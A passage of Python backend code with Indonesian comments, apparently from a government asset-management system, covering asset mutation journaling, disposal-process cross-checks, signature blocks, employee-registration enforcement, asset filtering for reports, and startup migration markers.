                            "%s kode %s ref %s", entri.get("asset_id"),
                            entri.get("kode_transaksi"), ref)
                return True
        # Stempel satker (REVIEW-9 R10). Jurnal ini dulu sengaja "ramping" tanpa
        # kode_satker, sehingga satu-satunya cara mengisolasinya adalah menyaring
        # lewat DAFTAR id aset milik satker — daftar yang tumbuh tak terbatas dan
        # dikirim sebagai $in pada SETIAP halaman Buku Barang. Dengan stempel,
        # daftar mutasi cukup difilter per field seperti koleksi lain.
        # Diturunkan dari kegiatan induk aset; pemanggil boleh mengoper sendiri.
        kode = str(entri.get("kode_satker") or "").strip()
        if not kode and entri.get("asset_id"):
            aset = await db.assets.find_one(
                {"id": entri["asset_id"]}, {"_id": 0, "activity_id": 1})
            act_id = str((aset or {}).get("activity_id") or "").strip()
            if act_id:
                act = await db.inventory_activities.find_one(
                    {"id": act_id}, {"_id": 0, "kode_satker": 1})
                kode = str((act or {}).get("kode_satker") or "").strip()
        await db.mutasi_bmn.insert_one({
            **entri, "id": str(_uuid.uuid4()), "kode_satker": kode,
            "created_at": _dt.now(_tz.utc).isoformat()})
        return True
    except Exception as e:  # jangan pernah mematahkan alur pemanggil
        logger.warning("catat_mutasi_bmn gagal: %s", e)
        return False


async def catat_jurnal_edit_harga(asset, harga_baru, oleh, sumber="assets"):
    """Jurnal Buku Barang 204/205 saat `purchase_price` diubah lewat EDIT
    (PUT/PATCH/ubah massal) — dulu jalur ini satu-satunya pengubah nilai
    yang SENYAP tanpa jejak jurnal (SIMAN/pemeliharaan/penilaian sudah
    berjurnal). Best-effort seperti `catat_mutasi_bmn`; tanpa selisih → no-op.

    `asset` = dokumen SEBELUM diubah (minimal id/asset_code/NUP/
    purchase_price); `harga_baru` = nilai sesudah.
    """
    from datetime import datetime as _dt, timezone as _tz

    from pembukuan_utils import parse_harga
    lama = parse_harga((asset or {}).get("purchase_price"))
    baru = parse_harga(harga_baru)
    selisih = baru - lama
    if abs(selisih) < 0.005:
        return False
    label = "massal" if sumber == "batch" else "manual"
    return await catat_mutasi_bmn({
        "asset_id": (asset or {}).get("id"),
        "kode_transaksi": "204" if selisih > 0 else "205",
        "kode_barang": str((asset or {}).get("asset_code") or ""),
        "nup": str((asset or {}).get("NUP") or ""),
        "tanggal_buku": _dt.now(_tz.utc).date().isoformat(),
        "jumlah": 0, "nilai": abs(selisih),
        "sumber_modul": sumber,
        "keterangan": (f"Edit {label} nilai perolehan "
                       f"(Rp{int(round(lama)):,} → Rp{int(round(baru)):,})"),
        "oleh": oleh or "system",
    })


async def proses_keluar_aktif(asset_ids):
    """Peta asset_id → daftar proses KELUAR aktif lintas register (audit G5
    #11 — penanda in-flight): usulan penghapusan (diusulkan/diproses), usulan
    pemindahtanganan (belum selesai/ditolak), dan BA pemusnahan. Dipakai cek
    silang non-blocking saat membuat usulan baru agar satu aset tidak duduk
    di dua jalur keluar sekaligus tanpa disadari."""
    ids = [str(a) for a in (asset_ids or []) if str(a or "").strip()]
    if not ids:
        return {}
    peta = {}

    def _tambah(aid, label):
        peta.setdefault(aid, [])
        if label not in peta[aid]:
            peta[aid].append(label)

    async for u in db.usulan_penghapusan.find(
            {"asset_id": {"$in": ids}, "status": {"$in": ["diusulkan", "diproses"]}},
            {"_id": 0, "asset_id": 1}):
        _tambah(u["asset_id"], "usulan penghapusan")
    async for r in db.pemindahtanganan.find(
            {"aset.asset_id": {"$in": ids},
             "status": {"$nin": ["selesai", "ditolak", "batal"]}},
            {"_id": 0, "aset.asset_id": 1}):
        for a in r.get("aset") or []:
            if a.get("asset_id") in ids:
                _tambah(a["asset_id"], "usulan pemindahtanganan")
    async for r in db.pemusnahan.find(
            {"aset.asset_id": {"$in": ids}}, {"_id": 0, "aset.asset_id": 1}):
        for a in r.get("aset") or []:
            if a.get("asset_id") in ids:
                _tambah(a["asset_id"], "BA pemusnahan")
    return peta


async def blok_ttd_kpb_titik(settings, per_iso=None, kode_satker=""):
    """Entri `_signature_block` "Mengetahui / Kuasa Pengguna Barang" dengan
    fallback garis-titik (pola BA/daftar) — nama/NIP dari registry pejabat.
    Penandatangan Non-ASN: baris NIP/NIK TIDAK dicetak (privasi).
    `kode_satker` membatasi KPB ke satker penerbit (kosong = semua, lama)."""
    from pegawai_utils import baris_identitas_ttd
    from pejabat_utils import jabatan_kapasitas_kpb
    kpb = await resolve_penandatangan_kpb(settings, per_iso, kode_satker)
    return {'pre': [''], 'header': 'Mengetahui,',
            'role': f"{jabatan_kapasitas_kpb(kpb)},",
            'nama': kpb["nama"] if kpb["nama"] != "-" else '...........................',
            'ttd_img': await ambil_ttd_img(kpb.get("ttd_file_id")),
            'after': baris_identitas_ttd(
                kpb["nip"], kpb.get("status_kepegawaian"))}


async def enforce_pegawai_terdaftar(pengguna_nip, nip_lama=""):
    """Evaluasi #4 / temuan #29 (OPT-IN, satu penegakan lintas jalur tulis):
    bila setelan `wajib_pegawai_terdaftar` ON dan NIP pengguna diisi tapi
    TIDAK terdaftar di Master Pegawai → HTTPException 400. Default OFF
    (perilaku lama; entri lapangan/offline & data lama tetap jalan).

    Tambahan (REVIEW-9): PENUGASAN BARU ke pegawai berstatus Meninggal Dunia
    DITOLAK tanpa opt-in — aset almarhum diselesaikan lewat BAST pengembalian
    almarhum (saksi ahli waris), bukan ditambah bebannya. `nip_lama` = NIP
    pemegang sebelum perubahan; bila sama (pemegang tidak berubah), edit field
    lain pada aset yang masih tercatat atas nama almarhum tetap diizinkan agar
    proses penyelesaian tidak terhalang."""
    nip = str(pengguna_nip or "").strip()
    if not nip:
        return
    if nip != str(nip_lama or "").strip():
        from pegawai_utils import is_meninggal
        peg = await db.pegawai.find_one(
            {"nip": nip}, {"_id": 0, "status": 1, "nama": 1})
        if not peg:
            # Orang luar (PGW-06) ikut ditolak bila berstatus Meninggal Dunia.
            peg = await db.pegawai_luar.find_one(
                {"nip": nip}, {"_id": 0, "status": 1, "nama": 1})
        if peg and is_meninggal(peg):
            raise HTTPException(
                status_code=400,
                detail=f"{peg.get('nama') or 'Pegawai'} (NIP {nip}) berstatus "
                       f"Meninggal Dunia — tidak dapat ditetapkan sebagai "
                       f"pengguna/pemegang baru. Gunakan BAST Pengembalian "
                       f"(Pemegang Wafat) untuk menyelesaikan aset almarhum.")
    settings = await db.report_settings.find_one(
        {"type": "global"}, {"_id": 0, "wajib_pegawai_terdaftar": 1}) or {}
    if not settings.get("wajib_pegawai_terdaftar"):
        return
    # Terdaftar = ada di Master Pegawai internal ATAU di direktori orang luar
    # (PGW-06). Semantiknya tetap tanpa scope satker, seperti sebelumnya.
    if not (await db.pegawai.find_one({"nip": nip}, {"_id": 1})
            or await db.pegawai_luar.find_one({"nip": nip}, {"_id": 1})):
        raise HTTPException(
            status_code=400,
            detail=f"NIP/NIK pengguna '{nip}' belum terdaftar di Master Pegawai. "
                   f"Daftarkan pegawai tersebut, atau nonaktifkan setelan "
                   f"'Wajib Pegawai Terdaftar'.")


async def filter_aset_perhitungan(query=None) -> dict:
    """Gerbang W9 untuk endpoint PERHITUNGAN lintas modul: batasi aset pada
    kegiatan inventarisasi yang LAYAK HITUNG (disahkan / tanggal selesai
    sudah lewat — fase selesai atau belum lengkap) dan singkirkan aset
    berkategori dummy. Kegiatan belum dimulai / berlangsung / menunggu
    validasi = lingkup modul Inventarisasi saja.

    Dipanggil SETELAH scoping satker: bila query sudah membawa
    `activity_id` ($in satker atau satu id), hasilnya di-IRIS dengan
    daftar kegiatan layak. Tampilan di dalam modul Inventarisasi TIDAK
    memakai filter ini."""
    from datetime import date as _date

    from report_filters import layak_hitung_kegiatan, tanpa_dummy_filter
    today = _date.today().isoformat()
    layak = set()
    async for a in db.inventory_activities.find(
            {}, {"_id": 0, "id": 1, "status_pengesahan": 1,
                 "tanggal_selesai": 1}):
        if layak_hitung_kegiatan(a, today):
            layak.add(a["id"])
    q = tanpa_dummy_filter(query)
    ada = q.get("activity_id")
    if isinstance(ada, dict) and "$in" in ada:
        q["activity_id"] = {"$in": [i for i in ada["$in"] if i in layak]}
    elif isinstance(ada, str):
        if ada not in layak:
            q["activity_id"] = {"$in": []}
    else:
        q["activity_id"] = {"$in": sorted(layak)}
    return q


async def filter_aset_pembukuan(user, query=None):
    """Sertakan penerimaan alih status yang dibukukan langsung oleh satker."""
    q = await filter_aset_perhitungan(await scope_query_aset(user, query))
    transfer = {"activity_id": "", "perolehan_transfer.tiket_id": {"$exists": True}}
    kode = kode_satker_user(user)
    if kode:
        transfer["kode_satker"] = kode
    kegiatan = q.pop("activity_id")
    return {"$and": [q, {"$or": [{"activity_id": kegiatan}, transfer]}]}


# ── Penanda migrasi startup (S6) ────────────────────────────────────────────
# Tiga backfill di server.py dulu berjalan pada SETIAP boot × jumlah worker —
# dua di antaranya collscan penuh atas `assets`. Penanda di `app_runtime`
# membuatnya sekali seumur hidup. Koleksi itu dipilih karena polanya sudah
# ada (kursor WebP, stempel activity-tracker: dokumen ber-_id bermakna +
# upsert) DAN karena ia di SKIP_COLLECTIONS backup — konsekuensinya penanda
# TIDAK dikosongkan restore, sehingga `bersihkan_penanda_migrasi()` wajib
# dipanggil pasca-restore (lihat routes/backup.py).

PREFIKS_MIGRASI = "migrasi:"


async def sudah_dimigrasi(nama: str) -> bool:
    """True bila migrasi `nama` sudah pernah TUNTAS.

    Ragu (query melempar) → False: ketiga backfill idempoten, jadi mengulang
    selalu lebih aman daripada melewatkan — fail-open yang disengaja.
    """
    try:
        return await db.app_runtime.find_one(
            {"_id": f"{PREFIKS_MIGRASI}{nama}"}, {"_id": 1}) is not None
    except Exception:
        return False


async def tandai_migrasi(nama: str) -> None:
    """Tandai migrasi `nama` tuntas. Panggil HANYA setelah kerjanya sukses —
    menandai sebelum/di jalur gagal mengubah 'non-fatal, akan diulang'
    menjadi 'gagal permanen dan senyap'."""
    try:
        await db.app_runtime.update_one(
            {"_id": f"{PREFIKS_MIGRASI}{nama}"},
            {"$set": {"selesai_pada": datetime.now(timezone.utc).isoformat()}},
            upsert=True)
    except Exception as e:
        logger.warning(
            f"Gagal menandai migrasi {nama} (akan diulang boot berikutnya): {e}")


async def bersihkan_penanda_migrasi() -> int:
    """Hapus SEMUA penanda migrasi — dipanggil PASCA-RESTORE.

    `app_runtime` ada di SKIP_COLLECTIONS sehingga tidak diisi dari arsip
    DAN tidak dikosongkan restore: tanpa pembersihan ini, DB hasil pemulihan
    arsip lama membawa penanda dari DB sebelumnya dan backfill (mis.
    normalisasi "Sudah Diinventarisasi") tak pernah jalan lagi — kerusakan
    data senyap. Filter ber-prefiks: kursor migrasi WebP dan stempel
    activity-tracker di koleksi yang sama TIDAK boleh ikut tersapu.
    """
    res = await db.app_runtime.delete_many(
        {"_id": {"$regex": f"^{PREFIKS_MIGRASI}"}})
    return res.deleted_count
